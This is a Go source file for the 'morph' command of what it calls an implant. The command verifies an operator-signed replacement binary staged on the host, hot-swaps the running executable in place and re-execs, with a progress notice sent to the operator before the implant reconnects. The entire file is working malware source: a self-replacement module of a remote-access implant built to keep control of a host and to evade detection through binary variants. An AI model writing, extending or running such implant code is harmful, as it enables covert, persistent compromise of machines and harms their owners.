package command

import (
	"context"
	"fmt"
	"os"
	"strings"

	"internal/sync-mesh/pkg/morph"
)

// MorphCommand implements Module I: runtime binary morphing. Given a path to a
// new, operator-signed rascal variant already staged on the host (e.g. via
// `upload`), it verifies the Ed25519 signature against the baked-in operator
// key, then hot-swaps the running executable and re-execs in place.
//
// Usage:
//
//	morph <path> <signature-b64>          verify + swap + re-exec (never returns on success)
//	morph verify <path> <signature-b64>   dry-run: verify only, report digest
//
// The signature is produced operator-side with `morph-sign <binary> <key>`.
type MorphCommand struct{}

func NewMorphCommand() *MorphCommand { return &MorphCommand{} }

func (c *MorphCommand) Name() string { return "morph" }
func (c *MorphCommand) Description() string {
	return "Hot-swap this implant with a signed binary variant (Ed25519) and re-exec in place (Module I)"
}

func (c *MorphCommand) Execute(ctx context.Context, args string) (string, error) {
	parts := strings.Fields(args)

	dryRun := false
	if len(parts) > 0 && parts[0] == "verify" {
		dryRun = true
		parts = parts[1:]
	}
	if len(parts) < 2 {
		return "", fmt.Errorf("usage: morph [verify] <path> <signature-b64>")
	}
	path, sig := parts[0], parts[1]

	data, err := os.ReadFile(path)
	if err != nil {
		return "", fmt.Errorf("read variant: %w", err)
	}

	if err := morph.Prepare(data, sig); err != nil {
		return "", fmt.Errorf("morph rejected: %w", err)
	}

	digest := morph.Digest(data)
	if dryRun {
		return morph.VerifiedLine(path, len(data), digest), nil
	}

	// syscall.Exec replaces the process image, so the normal response path
	// will not fire. Emit an out-of-band note first so the operator sees the
	// swap before the implant re-execs and reconnects.
	emitProgress(ctx, morph.SwapNotice(len(data), digest))

	if err := morph.ReplaceSelfAndExec(data); err != nil {
		return "", fmt.Errorf("morph failed: %w", err)
	}
	return "morphed", nil // unreachable on unix success
}
